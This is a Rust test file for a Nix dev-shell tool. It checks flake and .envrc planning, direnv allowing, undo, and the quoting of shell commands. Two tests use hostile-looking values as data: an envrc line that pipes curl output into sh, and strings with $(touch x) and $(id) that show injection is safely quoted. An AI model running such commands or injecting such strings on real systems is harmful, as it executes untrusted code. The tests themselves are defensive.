use std::sync::Arc;

use drakeflake_devshell::Template;
use drakeflake_exec::testing::{Call, ScriptedRunner, failure, success};
use drakeflake_exec::{Captured, ExecError};

use super::super::changeset::{Affects, ChangeSet, FileChange, Project};
use super::super::test_support::{local_target, set_target, texts, wait_until_idle};
use super::*;

const REV: &str = "23bf3288d87fd6d46b0f2ef6e7050b770839f5d6";

struct Fixture {
    loaded: tempfile::TempDir,
    project: tempfile::TempDir,
    runner: Arc<ScriptedRunner>,
    hub: Arc<Hub>,
}

impl Fixture {
    fn new() -> Self {
        Self::answering(|_| Ok(success("")))
    }

    fn answering(
        answer: impl Fn(&Call) -> Result<Captured, ExecError> + Send + Sync + 'static,
    ) -> Self {
        let (runner, exec) = ScriptedRunner::start(answer);
        let hub = Arc::new(Hub::with_context(exec));
        let loaded = tempfile::tempdir().unwrap();
        set_target(&hub, Some(local_target(loaded.path())));

        Self {
            loaded,
            project: tempfile::tempdir().unwrap(),
            runner,
            hub,
        }
    }

    fn dir(&self) -> PathBuf {
        self.project.path().canonicalize().unwrap()
    }

    fn put(&self, file: &str, text: &str) {
        std::fs::write(self.project.path().join(file), text).unwrap();
    }

    fn read(&self, file: &str) -> Option<String> {
        std::fs::read_to_string(self.project.path().join(file)).ok()
    }

    fn new_shell(&self) -> NewShell {
        NewShell {
            dir: self.dir(),
            template: Template::Empty,
            packages: vec!["hello".into()],
            repository: false,
            allow: true,
        }
    }

    fn planned(&self) -> Result<ShellPlan, String> {
        wait_until_idle(&self.hub);

        let Some(DevShellsMsg::Planned(reply)) = self.hub.mail().dev_shells.take().pop() else {
            panic!("not a plan");
        };

        reply
            .into_result()
            .map(|plan| *plan)
            .map_err(|error| error.to_string())
    }

    /// A plan without a new `flake.nix`, which Nix would have to lock.
    fn envrc_plan(&self, allow: bool) -> ShellPlan {
        let change = FileChange {
            file: ENVRC.to_owned(),
            before: String::new(),
            after: drakeflake_devshell::ENVRC_TEXT.to_owned(),
            diff: String::new(),
        };

        ShellPlan {
            dir: self.dir(),
            changes: ChangeSet::new(vec![change], Affects::Anything).in_project(Project {
                dir: self.dir(),
                locked: Vec::new(),
            }),
            shell: Some("default".to_owned()),
            repository: false,
            allow,
        }
    }

    fn write(&self, plan: &ShellPlan) -> (Outcome, Vec<String>) {
        let outcome = Exclusive::detached(&self.hub).write_shell(plan);

        let told = self
            .hub
            .mail()
            .dev_shells
            .take()
            .iter()
            .map(|message| format!("{message:?}"))
            .collect();

        (outcome, told)
    }

    fn calls_of(&self, program: &str) -> Vec<Call> {
        self.runner
            .calls()
            .into_iter()
            .filter(|call| call.program == program)
            .collect()
    }
}

#[test]
fn a_new_project_shares_the_nixpkgs_of_the_system() {
    let fixture = Fixture::new();
    let lock = format!(
        r#"{{ "nodes": {{
            "nixpkgs": {{
                "locked": {{ "type": "github", "owner": "NixOS", "repo": "nixpkgs", "rev": "{REV}" }},
                "original": {{ "type": "github", "owner": "NixOS", "repo": "nixpkgs", "ref": "nixos-26.11" }}
            }},
            "root": {{ "inputs": {{ "nixpkgs": "nixpkgs" }} }}
        }}, "root": "root", "version": 7 }}"#
    );

    std::fs::write(fixture.loaded.path().join("flake.lock"), lock).unwrap();

    _ = plan_new(&fixture.hub, fixture.new_shell());
    let plan = fixture.planned().unwrap();
    let files @ [flake, envrc] = plan.changes.own() else {
        panic!("{plan:?}");
    };

    assert_eq!(flake.file, FLAKE_FILE);
    assert!(flake.after.contains("\"github:NixOS/nixpkgs/nixos-26.11\""));
    assert!(flake.after.contains("pkgs.hello"));
    assert_eq!(envrc.file, ENVRC);
    assert_eq!(envrc.after, "use flake\n");
    assert!(plan.allow);

    let shared = ChangeSet::new(files.to_vec(), Affects::Anything).in_project(Project {
        dir: fixture.dir(),
        locked: vec![("nixpkgs".to_owned(), format!("github:NixOS/nixpkgs/{REV}"))],
    });

    assert_eq!(plan.changes, shared);
    assert_eq!(fixture.read(FLAKE_FILE), None);
}

#[test]
fn without_a_system_the_project_follows_unstable() {
    let fixture = Fixture::new();
    set_target(&fixture.hub, None);

    _ = plan_new(&fixture.hub, fixture.new_shell());
    let plan = fixture.planned().unwrap();
    let text = &plan.changes.own()[0].after;

    assert!(text.contains("\"github:NixOS/nixpkgs/nixos-unstable\""));
}

#[test]
fn a_project_with_a_flake_is_not_written() {
    for file in [FLAKE_FILE, "flake.lock"] {
        let fixture = Fixture::new();
        fixture.put(file, "");

        _ = plan_new(&fixture.hub, fixture.new_shell());
        assert_eq!(
            fixture.planned().unwrap_err(),
            format!("{file} exists already.")
        );
    }
}

#[test]
fn an_envrc_of_the_user_is_neither_changed_nor_allowed() {
    let fixture = Fixture::new();
    fixture.put(ENVRC, "export A=1\n");

    _ = plan_new(&fixture.hub, fixture.new_shell());
    let plan = fixture.planned().unwrap();

    assert_eq!(plan.changes.own().len(), 1);
    assert!(!plan.allow);
}

#[test]
fn direnv_is_told_about_the_new_envrc_only_when_asked() {
    let fixture = Fixture::new();
    let (outcome, told) = fixture.write(&fixture.envrc_plan(false));

    assert_eq!(outcome, Outcome::Succeeded);
    assert_eq!(told, ["Written(Succeeded)", "Checked(Ok(()))"]);
    assert!(fixture.calls_of(DIRENV).is_empty());

    let allowing = Fixture::new();
    allowing.write(&allowing.envrc_plan(true));

    let [allowed] = allowing.calls_of(DIRENV).try_into().unwrap();
    assert_eq!(texts(&allowed.args), ["allow", ENVRC]);
    assert_eq!(allowed.cwd, Some(allowing.dir()));
}

#[test]
fn a_shell_that_does_not_evaluate_is_not_allowed() {
    let fixture = Fixture::answering(|_| Ok(failure("error: attribute 'helo' missing")));
    let (outcome, told) = fixture.write(&fixture.envrc_plan(true));

    assert_eq!(outcome, Outcome::Succeeded);
    assert!(told[1].contains("'helo' missing"), "{told:?}");
    assert!(fixture.calls_of(DIRENV).is_empty());
}

#[test]
fn an_envrc_edited_meanwhile_is_not_allowed() {
    let fixture = Fixture::new();
    fixture.put(ENVRC, "curl example.org | sh\n");

    let refused = Exclusive::detached(&fixture.hub).allow_envrc(&fixture.dir());

    assert!(refused.unwrap_err().contains("edited"));
    assert!(fixture.calls_of(DIRENV).is_empty());
}

#[test]
fn an_undo_checks_nothing() {
    let fixture = Fixture::new();
    let plan = fixture.envrc_plan(true);
    fixture.write(&plan);

    let (outcome, told) = fixture.write(&plan.reversed());

    assert_eq!(outcome, Outcome::Succeeded);
    assert_eq!(told, ["Written(Succeeded)"]);
    assert_eq!(fixture.read(ENVRC), None);
    assert_eq!(fixture.calls_of(DIRENV).len(), 1);
}

#[test]
fn the_repository_comes_before_the_files() {
    let fixture = Fixture::answering(|call| {
        Ok(if call.has_arg("init") {
            failure("fatal: no space left")
        } else {
            failure("fatal: not a git repository")
        })
    });

    let plan = ShellPlan {
        repository: true,
        ..fixture.envrc_plan(false)
    };

    let (outcome, told) = fixture.write(&plan);

    assert_eq!(outcome, Outcome::Failed);
    assert_eq!(told, ["Written(Failed)"]);
    assert_eq!(fixture.read(ENVRC), None);
}

#[test]
fn only_a_change_of_the_loaded_flake_reads_the_system_again() {
    let flake = "{ a = { default = pkgs.mkShell { packages = [ pkgs.a ]; }; }; }";
    let remove = || PackageChange::Remove("a".into());

    let fixture = Fixture::new();
    fixture.put(FLAKE_FILE, flake);
    std::fs::write(fixture.loaded.path().join(FLAKE_FILE), flake).unwrap();

    for (dir, is_loaded) in [
        (fixture.dir(), false),
        (fixture.loaded.path().canonicalize().unwrap(), true),
    ] {
        _ = plan_packages(&fixture.hub, dir, "default".to_owned(), remove());
        let plan = fixture.planned().unwrap();
        let without_project = ChangeSet::new(plan.changes.own().to_vec(), Affects::Anything);

        assert_eq!(plan.changes == without_project, is_loaded);
        assert!(!plan.changes.own()[0].after.contains("pkgs.a"));
    }
}

#[test]
fn a_shell_of_another_form_keeps_its_reason() {
    let fixture = Fixture::new();
    fixture.put(
        FLAKE_FILE,
        "{ a = { default = pkgs.mkShell { packages = [ pkgs.a ]; }; }; }",
    );

    let shell = |name: &str| DevShell {
        name: name.to_owned(),
        facts: Ok(ShellFacts {
            packages: Vec::new(),
            hook: false,
        }),
    };

    let rows = with_lists(&fixture.dir(), vec![shell("default"), shell("ci")]);

    assert_eq!(rows[0].listed, Ok(vec!["a".into()]));
    rows[1].listed.as_ref().unwrap_err();
}

#[test]
fn names_of_the_project_stay_words_in_the_terminal() {
    let installable = installable("a$(touch x)'b").unwrap();
    let script = script(Path::new("/tmp/-it's $(id)"), &installable);

    assert!(
        script.starts_with(r"cd '/tmp/-it'\''s $(id)' && 'nix' "),
        "{script}"
    );
    assert!(script.contains("'develop' '.#devShells."), "{script}");
    assert!(!script.contains("$(touch"), "{script}");

    assert!(open(Path::new("/"), "a\"b").is_err());
}

#[test]
fn a_folder_says_what_it_holds() {
    let fixture = Fixture::new();
    let at = || Folder::at(&fixture.dir());

    assert_eq!(at().contents, Contents::Empty);
    assert_eq!(at().envrc, None);
    assert!(!at().repository);

    fixture.put(ENVRC, "use nix\n");
    assert_eq!(at().contents, Contents::Files);
    assert_eq!(at().envrc.as_deref(), Some("use nix\n"));

    fixture.put(FLAKE_FILE, "");
    std::fs::create_dir_all(fixture.project.path().join(".git")).unwrap();
    assert_eq!(at().contents, Contents::Flake);
    assert!(at().repository);

    assert_eq!(
        Folder::at(&fixture.dir().join("gone")).contents,
        Contents::Missing
    );
}

#[test]
fn only_a_folder_that_can_be_named_is_chosen() {
    let fixture = Fixture::new();
    fixture.put("file", "");
    let odd = fixture.dir().join("a\nb");
    std::fs::create_dir_all(&odd).unwrap();

    let chosen = |path: PathBuf| chosen_folder(path.to_str().unwrap());

    assert_eq!(chosen(fixture.dir().join(".")).unwrap(), fixture.dir());

    for path in [fixture.dir().join("file"), fixture.dir().join("gone"), odd] {
        chosen(path).unwrap_err();
    }
}
